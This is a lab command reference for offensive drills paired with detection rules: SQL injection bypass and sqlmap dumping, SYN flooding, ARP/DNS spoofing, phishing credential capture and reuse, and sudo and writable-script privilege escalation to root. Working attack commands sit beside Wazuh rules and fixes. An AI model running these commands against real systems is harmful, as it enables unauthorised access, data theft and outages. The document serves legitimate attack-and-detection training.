# Fenrir Lab — Drill Command Reference

Copy-paste command reference for the offensive drills, one section per drill.
Each section is filled in once that drill has been run and validated live.
Companion to `Fenrir_AttackDefense_Writeups.md` (the narrative + findings) and
`Fenrir_Offensive_Expansion_Roadmap.md` (the plan).

Lab only — every command targets a host Jason owns inside the isolated range.
Kali (10.60.0.50) is the attack box. Targets live on the OT/DMZ hosts.

---

## Drill 1 — SQL Injection  (status: COMPLETE 2026-12-04)
**Target:** Well Records Portal — Flask + SQLite on `srv` (10.70.0.10:8000)

```bash
# --- 0. Readiness (portal is a systemd service now, so it's already running) ---
systemctl status wellportal --no-pager    # on srv: want "active (running)"
curl -s -o /dev/null -w "%{http_code}\n" http://10.70.0.10:8000/login   # on Kali: want 200

# --- 1. Manual auth bypass (prove it by hand) ---
# bad login -> 200 (bounced back to the login page):
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://10.70.0.10:8000/login \
  --data-urlencode "username=admin" --data-urlencode "password=wrong"
# injection -> 302 (logged in; the WHERE clause is forced always-true):
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://10.70.0.10:8000/login \
  --data-urlencode "username=admin' OR '1'='1' -- " --data-urlencode "password=x"

# --- 2. sqlmap on the login form ---
# default level/risk MISSES it (lesson: a clean scan is NOT proof of safety):
sqlmap -u "http://10.70.0.10:8000/login" --data="username=admin&password=x" -p username --batch
# crank it up -> injectable 4 ways, backend fingerprinted as SQLite:
sqlmap -u "http://10.70.0.10:8000/login" --data="username=admin&password=x" -p username --level 5 --risk 3 --batch

# --- 3. sqlmap on the search page (gated: needs a login session first) ---
# log in via the bypass and save the session cookie:
curl -s -c /tmp/wp.cookies -o /dev/null -X POST http://10.70.0.10:8000/login \
  --data-urlencode "username=admin' OR '1'='1' -- " --data-urlencode "password=x"
COOKIE=$(grep session /tmp/wp.cookies | awk '{print $7}')
# dump the database through the authenticated search injection:
sqlmap -u "http://10.70.0.10:8000/search?q=test" -p q --cookie="session=$COOKIE" --batch --dump

# --- 4. Fire one injection the blue side will catch (Wazuh rule 31103) ---
curl -s -G "http://10.70.0.10:8000/search" --data-urlencode "q=zzz UNION SELECT 1,2,3,4" \
  -o /dev/null -w "%{http_code}\n"
# then: Wazuh -> Threat Hunting -> agent.name:srv, last 15 min -> "SQL injection attempt"
```

**Blue-side catch:** Wazuh rule **31103 "SQL injection attempt"** (level 7), via the
portal access log (`/var/log/wellportal/access.log`, apache format) watched by the
`srv` agent. **Gap:** GET `/search` is caught (payload in the URL); POST `/login`
is not (payload in the body) — needs a WAF. **Real fix:** parameterized queries.

---

## Drill 2 — Denial of Service (Enterprise)  (status: COMPLETE 2026-12-05)
**Tool:** hping3 (SYN flood)   **Target:** the throwaway portal, `srv` 10.70.0.10:8000
**NOTE:** This is the *enterprise* DoS. The *OT* DoS (Modbus flood vs a pump) is a
separate, later drill — never flood the fleet control as part of this one.

```bash
# --- Pre-flight (Kali) ---
which hping3 || sudo apt install -y hping3
curl -s -o /dev/null -w "%{http_code}\n" http://10.70.0.10:8000/login   # want 200

# --- Watcher: run in a SECOND Kali terminal to see the DoS land ---
while true; do curl -s -o /dev/null -w "%{http_code} %{time_total}s\n" --max-time 3 http://10.70.0.10:8000/login; sleep 1; done

# --- The flood (terminal 1). Let it run ~10-15s, then Ctrl+C. Do not leave running. ---
sudo hping3 -S -p 8000 --flood 10.70.0.10
#   -S = SYN packets,  -p 8000 = target port,  --flood = as fast as the NIC allows
# Watch terminal 2: 200s turn to 000 (timeouts) during the flood, recover after Ctrl+C.
```

**Blue-side check (OPNsense):**
- `Firewall -> Diagnostics -> States`, filter `10.70.0.10` — watch the entry count
  during a flood. Baseline ~70; an unmitigated flood hit **131,279** in ~15s.
- `Firewall -> Settings -> Advanced -> Firewall Maximum States` = **200,500** (the
  ceiling the whole firewall shares). The unmitigated flood ate ~65% of it.
- Wazuh is usually quiet here: an allowed-port flood produces no block events.
  The only real signal is state-table growth / connection rate.

**Mitigation (OPNsense rule: office/ENT -> srv 10.70.0.10:8000, Advanced features):**
- `Max source states` = **500**   (max state entries per single host)
- `Max new connections` = **100 / 10 seconds**   (per-source new-connection rate cap)
  -> re-flood pins the state count at ~1,000 and stable (vs 131,279). ~99% cut.
- `State Type` = **synproxy state**   (firewall completes the TCP handshake before
  creating any state -> a half-open SYN flood creates ZERO states; TCP-only, +CPU).

**Re-test after mitigation (Kali):**
```bash
# same flood; watch Firewall -> Diagnostics -> States stay pinned near baseline
sudo hping3 -S -p 8000 --flood 10.70.0.10
```

**NEXT (not yet done):** add a Wazuh/OPNsense rule on state-table utilization or
per-source connection rate so a flood *alerts*, instead of only being absorbed.

---

## Drill 3 — Man-in-the-Middle: ARP + DNS Spoofing  (status: COMPLETE 2026-12-06)
**Tool:** bettercap   **Targets:** ws (10.60.0.20) and the ENT gateway (10.60.0.1), all on ENT/VMnet3
**NOTE:** L2 attack — only works inside one broadcast domain. Kali can MITM the ENT LAN; it CANNOT
reach the Command Center/fleet (behind OT-R1, and WireGuard-encrypted). This is the enterprise-side drill.

```bash
# --- Pre-flight (Kali) ---
which bettercap || sudo apt install -y bettercap
sudo bettercap -iface eth0        # ENT interface -> drops into the bettercap prompt
```

Inside the bettercap prompt:
```
# --- 1. Map the segment ---
net.probe on
net.show                          # note ws 10.60.0.20, gateway 10.60.0.1 + their MACs

# --- 2. Get in the middle (poison ws <-> gateway) ---
set arp.spoof.targets 10.60.0.20
set arp.spoof.fullduplex true     # poison BOTH the victim and the gateway
arp.spoof on
net.sniff on                      # DNS/ICMP show in cleartext; TLS/SSH stay opaque

# --- 3. Forge DNS: point a domain at Kali ---
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 10.60.0.50
dns.spoof on
```

```bash
# --- Verify the MITM from the victim (ws) ---
arp -a | grep 10.60.0.1           # gateway now shows Kali's MAC (00:0c:29:65:6e:fd)
nslookup example.com 10.60.0.1    # returns 10.60.0.50 (forged, incl. an IPv6 answer)

# --- Content injection: serve a page on Kali (second Kali terminal) ---
mkdir -p ~/spoofpage && cd ~/spoofpage
echo '<h1>Intercepted by Kali - DNS spoofed</h1>' > index.html
sudo python3 -m http.server 80
# on ws:  http://example.com  -> Kali's page (GET logged)   |   https://example.com -> cert error (HSTS wall)
```

**Teardown (ALWAYS — never leave the lab poisoned):**
```
# in bettercap:
arp.spoof off
dns.spoof off
# Ctrl+C the http.server. On ws confirm: arp -a shows the real gateway MAC again, and internet works.
```

**Blue side — detect the L2 attack the perimeter IDS can't see:**
```bash
# Sensor on the segment (ws, Fedora). NOTE the dnf proxy gotcha on direct-internet boxes:
sudo dnf install -y arpwatch --setopt='proxy=' --setopt=ip_resolve=4 --disablerepo="*" --enablerepo="fedora,updates"
sudo arpwatch -i ens33            # baselines real MACs; logs "changed ethernet address"/"flip flop" on a change

# Wazuh AGENT (ws) -- /var/ossec/etc/ossec.conf, inside <ossec_config>:
#   <localfile>
#     <log_format>journald</log_format>
#     <location>journald</location>
#     <filter field="_COMM">arpwatch</filter>
#   </localfile>
sudo systemctl restart wazuh-agent

# Wazuh MANAGER (siem) -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="arpwatch,">
#     <rule id="100210" level="10">
#       <program_name>arpwatch</program_name>
#       <regex type="pcre2">changed ethernet address|flip flop</regex>
#       <description>Possible ARP spoofing: a host's MAC-to-IP binding changed on the LAN (arpwatch)</description>
#       <mitre><id>T1557.002</id></mitre>
#       <group>arp_spoofing,attack,</group>
#     </rule>
#   </group>
sudo systemctl restart wazuh-manager

# Re-arm the spoof on Kali -> Wazuh rule 100210 (level 10, T1557.002) fires. Watch on siem:
sudo tail -f /var/ossec/logs/alerts/alerts.log
```

**Mitigation (host-side, proven):**
```bash
# on ws -- pin the gateway's real MAC so forged replies bounce:
sudo ip neigh replace 10.60.0.1 lladdr 00:0c:29:a4:fa:28 dev ens33 nud permanent
ip neigh show 10.60.0.1           # PERMANENT + real MAC; holds under a live spoof
```
**Full fix:** pin BOTH ends (ws + a static mapping on OPNsense), or move critical hosts behind the managed
switch for Dynamic ARP Inspection. The ENT segment is a VMware vSwitch — no DAI there.

**Blue-side catch:** Wazuh rule **100210** (level 10, T1557.002) via arpwatch on ws -> journald -> agent.
**Gap the drill exposed:** the perimeter IDS/SIEM is blind to intra-segment L2 attacks — detection must live
on the segment.

---
## Drill 4 — Internal Phishing (GoPhish)  (status: COMPLETE 2026-12-08)

# Target: Keith (office admin), keith@fraclab.lan. Victim reads mail on ws (ENT);
# landing page on Kali (ENT) so the click->capture stays on-segment (no firewall in path).

# --- A. Victim mailbox/client on ws (Fedora/ENT) ---
# fix the stray DMZ-proxy line so dnf works on this direct-internet box, then install Thunderbird:
sudo sed -i 's/^proxy=/#proxy=/' /etc/dnf/dnf.conf
sudo dnf install -y thunderbird
# Thunderbird account (manual / "Advanced configuration"):  address keith@fraclab.lan
#   IMAP  srv.fraclab.lan:993  SSL/TLS   LOGIN name: keith
#   SMTP  srv.fraclab.lan:587  STARTTLS  LOGIN name: keith
#   (PAM auth = system user 'keith'; the full address as username = "user unknown". set pwd: sudo passwd keith)

# --- B. Open ENT->srv mail path (BOTH gates) ---
# OPNsense: Firewall>Aliases port alias ENT_mail_srv = 587,993 ;
#           Firewall>Rules>ENT: pass  ENT net -> 10.70.0.10  dport ENT_mail_srv
# srv host firewall (firewalld) -- mirrors the Command Center mail rules:
sudo firewall-cmd --permanent --zone=public --add-rich-rule='rule family="ipv4" source address="10.60.0.0/24" port port="993" protocol="tcp" accept'
sudo firewall-cmd --permanent --zone=public --add-rich-rule='rule family="ipv4" source address="10.60.0.0/24" port port="587" protocol="tcp" accept'
sudo firewall-cmd --reload
# verify reachability from ws:
for p in 993 587; do timeout 5 bash -c "echo > /dev/tcp/10.70.0.10/$p" 2>/dev/null && echo "$p OPEN" || echo "$p BLOCKED"; done

# --- C. Fix the mail TLS cert (stock certs were self-signed AND name-mismatched) ---
# on srv: ONE proper self-signed cert for srv.fraclab.lan (with SAN), used by BOTH Postfix and Dovecot:
sudo openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout /etc/pki/tls/private/srv.fraclab.lan.key -out /etc/pki/tls/certs/srv.fraclab.lan.crt \
  -days 1095 -subj "/C=US/O=Fenrir Lab/CN=srv.fraclab.lan" \
  -addext "subjectAltName=DNS:srv.fraclab.lan,DNS:srv,IP:10.70.0.10"
sudo chmod 600 /etc/pki/tls/private/srv.fraclab.lan.key
sudo postconf -e 'smtpd_tls_cert_file=/etc/pki/tls/certs/srv.fraclab.lan.crt'
sudo postconf -e 'smtpd_tls_key_file=/etc/pki/tls/private/srv.fraclab.lan.key'
sudo sed -i -E 's|^ssl_cert\s*=.*|ssl_cert = </etc/pki/tls/certs/srv.fraclab.lan.crt|; s|^ssl_key\s*=.*|ssl_key = </etc/pki/tls/private/srv.fraclab.lan.key|' /etc/dovecot/conf.d/10-ssl.conf
sudo systemctl restart postfix dovecot        # RESTART, not reload -- certs load at startup
# verify from ws (both must show CN=srv.fraclab.lan):
echo | openssl s_client -connect srv.fraclab.lan:993 2>/dev/null | openssl x509 -noout -subject
echo | openssl s_client -connect srv.fraclab.lan:587 -starttls smtp 2>/dev/null | openssl x509 -noout -subject
# TB: Certificates > Manage Certificates > Authorities > Import srv.fraclab.lan.crt ("trust to identify email servers")

# --- D. Sender/relay account for GoPhish (on srv) ---
sudo useradd -m -s /sbin/nologin itsupport && sudo passwd itsupport

# --- E. GoPhish (Kali) ---
cd /usr/lib/gophish && sudo ./gophish --config /etc/gophish/config.json   # admin UI https://127.0.0.1:3333
#   (admin pwd = the random one printed in the FIRST-RUN/db-init log, NOT the gophish-start script line)
# Sending Profile:  From "Fenrir IT Support <itsupport@fraclab.lan>"  Host 10.70.0.10:587  user itsupport  [x] Ignore Certificate Errors
# Email Template:   subj "Action required: your mailbox password expires today"; button href="{{.URL}}"; keep {{.Tracker}}
# Landing Page:     Fenrir Mail login clone; [x] Capture Submitted Data  [x] Capture Passwords
# Campaign:         URL = http://10.60.0.50   <-- MUST include http:// ({{.URL}} = <campaign URL>?rid=<id>; schemeless = dead link)
# Launch -> on ws: open the mail, click "Verify my account" -> landing page -> submit -> GoPhish: Opened/Clicked/Submitted Data
#   (if TB won't open links: xdg-settings set default-web-browser firefox.desktop ; or right-click link > Copy, paste in Firefox)

# --- F. Find the attack in the mail log (evidence) ---
sudo grep -iE 'sasl_username|submission' /var/log/maillog | tail
#   client=unknown[10.60.0.50], sasl_method=PLAIN, sasl_username=itsupport   <-- the phishing-relay fingerprint

# --- G. Blue side: point the SIEM at the mail log + rule ---
# Wazuh AGENT (srv) -- add inside <ossec_config>:
#   <localfile><log_format>syslog</log_format><location>/var/log/maillog</location></localfile>
sudo systemctl restart wazuh-agent
# confirm it's tailing:  sudo grep -i maillog /var/ossec/logs/ossec.log   -> "Analyzing file: '/var/log/maillog'"
# Wazuh MANAGER (siem) -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="postfix,phishing,">
#     <rule id="100410" level="10">
#       <if_sid>3320</if_sid>
#       <match>sasl_username=itsupport</match>
#       <description>Internal phishing relay: service mailbox 'itsupport' authenticated to Postfix submission and sent mail (internal spearphishing)</description>
#       <mitre><id>T1534</id></mitre>
#     </rule>
#   </group>
# TEST before restart (catches duplicate-id + confirms decode/rule path):
echo 'Dec  7 23:46:00 srv postfix/submission/smtpd[1]: X: client=unknown[10.60.0.50], sasl_method=PLAIN, sasl_username=itsupport' | sudo /var/ossec/bin/wazuh-logtest
#   want Phase 3 -> id '100410' level '10', NO "Rule ID is duplicated" warning
sudo systemctl restart wazuh-manager
# re-send the phish -> Wazuh > Threat Hunting -> rule.id:100410 (level 10, T1534)

# --- Mitigation: layered (no single config fix) ---
# detect+respond (rule 100410) | MFA on mailboxes (removes the payoff) | restrict 587 relay / sender-login match | user reporting

# --- H. Follow-on: credential reuse (T1078) -- COMPLETE 2026-12-08 ---
# Red (Kali): reuse the captured password to log into Keith's mailbox FROM the attacker box.
cat > ~/imap_login.py <<'PYEOF'
#!/usr/bin/env python3
import imaplib, ssl, sys, getpass
host = sys.argv[1] if len(sys.argv) > 1 else '10.70.0.10'
user = sys.argv[2] if len(sys.argv) > 2 else 'keith'
pw   = getpass.getpass(f'Password for {user}: ')
M = imaplib.IMAP4_SSL(host, 993, ssl_context=ssl._create_unverified_context())
print('LOGIN:', M.login(user, pw)[0]); M.logout()
PYEOF
python3 ~/imap_login.py 10.70.0.10 keith        # LOGIN: OK  -> Dovecot logs keith from Kali 10.60.0.50

# Evidence (srv): same user, two source IPs
sudo journalctl -u dovecot | grep -iE 'Login: user=<keith>' | tail
#   rip=10.60.0.20 = ws (legit)   |   rip=10.60.0.50 = Kali (attacker)

# Blue (siem) -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="dovecot,credential_reuse,">
#     <rule id="100420" level="10">
#       <if_sid>9701</if_sid>
#       <match negate="yes">rip=10.60.0.20</match>
#       <description>Credential reuse: mailbox login from an unexpected source (only ws 10.60.0.20 is a known mail client)</description>
#       <mitre><id>T1078</id></mitre>
#     </rule>
#   </group>
# GOTCHAS (both cost time):
#   * <srcip>!IP</srcip> negation is BROKEN in 4.14 -- it MATCHES the IP instead of excluding it
#     (fires on legit logins, misses the attacker). Use <match negate="yes">rip=...</match> instead.
#   * dstuser is a reserved static field -> cannot use <field name="dstuser"> or a bare <dstuser> tag.
# TEST BOTH directions (the decoder gives srcip=.50/.20; 9701 is the parent auth-success rule):
echo 'Dec 8 00:00 srv dovecot[1]: imap-login: Login: user=<keith>, method=PLAIN, rip=10.60.0.50, lip=10.70.0.10, TLS' | sudo /var/ossec/bin/wazuh-logtest  # -> 100420 level 10
echo 'Dec 8 00:00 srv dovecot[1]: imap-login: Login: user=<keith>, method=PLAIN, rip=10.60.0.20, lip=10.70.0.10, TLS' | sudo /var/ossec/bin/wazuh-logtest  # -> 9701  level 3
sudo systemctl restart wazuh-manager
python3 ~/imap_login.py 10.70.0.10 keith        # live -> Wazuh > Threat Hunting > rule.id:100420 (T1078)

# The fix that actually STOPS this: MFA on mailboxes -- a stolen password alone must not be a complete key.

---
## Drill 5 — Privilege Escalation (sudo GTFOBins)  (status: COMPLETE 2026-12-09)

# Chains off the phish: phished mail password reused for the ws login -> low-priv shell -> local root.

# --- A. Fleet the misconfig (the "helpful" backup grant) on ws ---
echo 'keith ALL=(root) /usr/bin/tar' | sudo tee /etc/sudoers.d/20-keith-backup
sudo chmod 440 /etc/sudoers.d/20-keith-backup
sudo visudo -cf /etc/sudoers.d/20-keith-backup        # -> parsed OK
sudo passwd keith                                     # set ws login password = the phished mail password (reuse chain)

# --- B. Red: foothold + escalate (from Kali) ---
ssh keith@10.60.0.20                                  # phished password reused -> shell on ws
sudo -l                                               # (root) /usr/bin/tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh   # -> root shell (sh-5.x#)
id                                                    # uid=0(root)
head -3 /etc/shadow                                   # proof of impact

# --- C. Evidence (ws): sudo logs the full command ---
sudo grep 'checkpoint-action' /var/log/secure | tail
#   keith : ... USER=root ; COMMAND=/usr/bin/tar ... --checkpoint-action=exec=/bin/sh   <-- the fingerprint

# --- D. Blue: make sure the agent reads the sudo log, then the rule ---
# ws AGENT -- add /var/log/secure as its OWN block (do NOT blanket-sed </ossec_config> on a multi-block config):
#   <ossec_config>
#     <localfile><log_format>syslog</log_format><location>/var/log/secure</location></localfile>
#   </ossec_config>
sudo systemctl restart wazuh-agent
sudo grep -i "Analyzing file: '/var/log/secure'" /var/ossec/logs/ossec.log   # confirm it's tailing
# siem MANAGER -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="sudo,privilege_escalation,">
#     <rule id="100430" level="12">
#       <if_group>sudo</if_group>
#       <field name="command" type="pcre2">checkpoint-action=exec|--to-command|-exec[ =]+(/bin/|/usr/bin/)?(sh|bash|dash|zsh)\b</field>
#       <description>Privilege escalation via sudo GTFOBins: a sudo'd binary used a shell-escape flag to spawn a shell as root</description>
#       <mitre><id>T1548.003</id></mitre>
#     </rule>
#   </group>
echo 'Dec 9 00:00 fedora sudo[1]:   keith : TTY=pts/2 ; PWD=/home/keith ; USER=root ; COMMAND=/usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh' | sudo /var/ossec/bin/wazuh-logtest   # -> id 100430 level 12
sudo systemctl restart wazuh-manager
# re-fire from Kali -> Wazuh > Threat Hunting > rule.id:100430 (level 12, T1548.003)

# !!! GOTCHA that cost real time: a blanket `sed 's#</ossec_config>#...#'` BROKE the ws agent.
#     ws has MULTIPLE <ossec_config> blocks AND an orphaned arpwatch localfile ABOVE the first block,
#     so the sed produced "Invalid element: 'localfile'" -> "No client configured. Exiting" (agent offline).
#     FIX: wrap the orphan localfile in its own <ossec_config>; add new localfiles as their own appended block.
#     (lines were 6-10 before the first <ossec_config>: `sudo sed -i '10a </ossec_config>'; sudo sed -i '6i <ossec_config>'`)

# --- E. Mitigate: remove the grant (no safe sudo on a GTFOBin) ---
sudo rm /etc/sudoers.d/20-keith-backup
# verify dead (from Kali as keith): sudo -l -> "may not run sudo"; the escape -> "not in the sudoers file" (+ its own alert)
# proper backups = a root-owned script on a systemd timer, NOT user-invoked sudo tar.

# Detection scope: 100430 catches COMMAND-LINE escapes (tar/find/--to-command). In-program escapes (vi :!sh, less !sh,
#   python -c) need auditd execve monitoring (shell with euid=0 under a sudo'd non-shell parent) = the complete fix.
# NEXT priv-esc (#3 on the to-do): known-CVE local root -> PwnKit (CVE-2021-4034) / Sudo Baron Samedit.


## Privilege Escalation #2 — Writable Root-Run Script  (status: COMPLETE 2026-12-12)
# Write-up 008. Same keith foothold (no sudo). Root via a WORLD-WRITABLE script executed by a
# ROOT systemd timer. T1053 (Scheduled Task/Job) + T1548 (Abuse Elevation). The complement to
# Drill 5: there the misconfig was sudo, here it's file perms on a scheduled job.

# --- A. Insert the misconfig (root/sudo on ws) ---
sudo mkdir -p /opt/maint
sudo tee /opt/maint/cleanup.sh >/dev/null <<'SH'
#!/bin/bash
find /tmp -type f -atime +7 -delete 2>/dev/null
SH
sudo chmod 0777 /opt/maint/cleanup.sh            # the vuln: world-writable, root-executed
sudo tee /etc/systemd/system/fenrir-maint.service >/dev/null <<'SVC'
[Unit]
Description=Fenrir maintenance cleanup
[Service]
Type=oneshot
ExecStart=/opt/maint/cleanup.sh
SVC
sudo tee /etc/systemd/system/fenrir-maint.timer >/dev/null <<'TMR'
[Unit]
Description=Run Fenrir maintenance (lab)
[Timer]
OnBootSec=1min
OnUnitActiveSec=2min
[Install]
WantedBy=timers.target
TMR
sudo systemctl daemon-reload && sudo systemctl enable --now fenrir-maint.timer

# --- B. Red: keith (no sudo) enumerates + escalates ---
su - keith
find / -xdev -type f -perm -0002 ! -type l 2>/dev/null | grep -vE '^/(proc|sys)'   # -> /opt/maint/cleanup.sh
systemctl cat fenrir-maint.service        # ExecStart=/opt/maint/cleanup.sh, NO User= => runs as ROOT
#   two facts = root: user-writable + run-by-root
echo 'cp /bin/bash /opt/.rootbash && chmod 4755 /opt/.rootbash' >> /opt/maint/cleanup.sh
#   !! /tmp is mounted nosuid (findmnt /tmp -> rw,nosuid,...) so a SUID drop in /tmp is IGNORED.
#      Land it on the root fs (/opt) instead. Hit this live -> good story.
# wait one timer tick (<=2 min), then:
ls -l /opt/.rootbash                      # -rwsr-xr-x root root
/opt/.rootbash -p ; id                    # euid=0(root)   (-p = do NOT drop privileges)

# --- C. Blue: realtime FIM on the root-run script ---
# ws AGENT -- inside <syscheck> in /var/ossec/etc/ossec.conf (anchored 'a\' insert, never blanket-sed):
#   <directories check_all="yes" realtime="yes" report_changes="yes">/opt/maint</directories>
sudo systemctl restart wazuh-agent
#   confirm armed: sudo grep -iE "opt/maint|real-?time" /var/ossec/logs/ossec.log
#     -> "Directory set for real time monitoring: '/opt/maint'" + "Real-time ... started"
# siem MANAGER -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="syscheck,">
#     <rule id="100520" level="12">
#       <if_group>syscheck</if_group>
#       <field name="file" type="pcre2">^/opt/maint/</field>
#       <description>FIM: root-run maintenance script changed ($(file)) - possible privesc via writable scheduled job</description>
#       <mitre><id>T1053</id><id>T1548</id></mitre>
#     </rule>
#   </group>
sudo systemctl restart wazuh-manager

# --- D. Trip it + read the evidence ---
# as keith: echo '# tamper test '"$(date +%s)" >> /opt/maint/cleanup.sh
# siem: sudo grep -A25 "Rule: 100520" /var/ossec/logs/alerts/alerts.log
#   -> level 12; "Permissions: rwxrwxrwx" (ROOT CAUSE right in the alert); "What changed:" diff w/ the injected line
# GOTCHAS:
#   * /tmp nosuid defeats the classic /tmp SUID drop -> use the root fs (/opt).
#   * realtime FIM shows THAT it changed, not WHO -> whodata="yes" (auditd-backed) stamps the acting UID = attribution fix.

# --- E. Fix (verified) ---
sudo chown root:root /opt/maint/cleanup.sh ; sudo chmod 0755 /opt/maint/cleanup.sh ; sudo chmod 0755 /opt/maint
sudo rm -f /opt/.rootbash /tmp/rootbash
# restore the script's legit content (sudo tee ... as in step A), then prove it's dead:
#   as keith: echo x >> /opt/maint/cleanup.sh   -> "Permission denied"
# deeper: run the unit as a non-root service account if it doesn't need root; or systemd sandbox (ProtectSystem=strict).


## Privilege Escalation #3 — PwnKit (CVE-2021-4034), DETECTION on a patched fleet  (status: COMPLETE 2026-12-12)
# Write-up 009. Run as a detection drill, NOT a live exploit (no exploit code): ws is FC45/polkit-127,
# past the 0.120 fix and not downgradable, so the attempt is detected instead of re-creating the bug.
# Chose this over (A) a purpose-built vuln box and (B) a source-built vuln pkexec. T1068 / T1548.001.

# --- A. Vuln-mgmt evidence (patched -> not vulnerable) ---
rpm -q polkit                      # polkit-127-5.fc45  (CVE-2021-4034 fixed in 0.120 -> not vulnerable)
dnf --showduplicates list polkit   # only 127-5 offered; no vulnerable RPM installable on FC45

# --- B. Sensor note: auditd did NOT capture execve on this host ---
# Tried path+perm, -w -p x, and -S execve -F exe= (b64+b32). All LOADED (auditctl -l) but produced
# ZERO SYSCALL records (ausearch -k pwnkit / -c pkexec empty). auditctl -s: enabled 1, failure 1,
# backlog_limit 64 -> host not booted audit=1. LESSON: verify the event lands before writing rules.
# Staged rule kept for when auditd is fixed:
#   /etc/audit/rules.d/pwnkit.rules:
#     -a always,exit -F arch=b64 -S execve -F exe=/usr/bin/pkexec -k pwnkit
#     -a always,exit -F arch=b32 -S execve -F exe=/usr/bin/pkexec -k pwnkit

# --- C. Detection via journald (the sensor that works here; agent already forwards journald) ---
# ws AGENT -- add a pkexec journald reader as its OWN <ossec_config> block (existing one filters arpwatch only):
#   <ossec_config>
#     <localfile>
#       <log_format>journald</log_format>
#       <location>journald</location>
#       <filter field="_COMM">pkexec</filter>
#     </localfile>
#   </ossec_config>
sudo systemctl restart wazuh-agent
# siem MANAGER -- append to /var/ossec/etc/rules/local_rules.xml:
#   <group name="pkexec,privilege_escalation,">
#     <rule id="100530" level="7">
#       <program_name>pkexec</program_name>
#       <match>Executing command</match>
#       <description>pkexec: a command was executed as root via pkexec</description>
#       <mitre><id>T1548.001</id></mitre>
#     </rule>
#     <rule id="100531" level="12">
#       <program_name>pkexec</program_name>
#       <match type="pcre2">variable was not found the /etc/shells|contains suspicious content|GCONV_PATH</match>
#       <description>Possible PwnKit (CVE-2021-4034) exploitation attempt against pkexec</description>
#       <mitre><id>T1068</id></mitre>
#     </rule>
#   </group>
sudo systemctl restart wazuh-manager

# --- D. Validate ---
# 100530 LIVE: as keith -> pkexec /usr/bin/id ; then on siem:
sudo grep "Rule: 100530" /var/ossec/logs/alerts/alerts.log | tail
# 100531 via logtest (documented PwnKit signature, no exploit run):
#   sudo /var/ossec/bin/wazuh-logtest
#   paste: Jan 26 00:00:00 fedora pkexec[12345]: The value for the SHELL variable was not found the /etc/shells file
#   -> fires 100531 (level 12, T1068)

# --- E. Honest caveat ---
# A PATCHED pkexec makes a FAILED attempt near-silent (fix rejects argc==0 early). journald catches a
# VULNERABLE host loudly (higher-value: the pre-patch window); the raw argc==0 execve on a patched box
# needs auditd -> the deferred follow-up above. Patch hygiene is the primary control; detection is layered on top.

---

_(The OT-side drills get their own sections here as they are run.)_
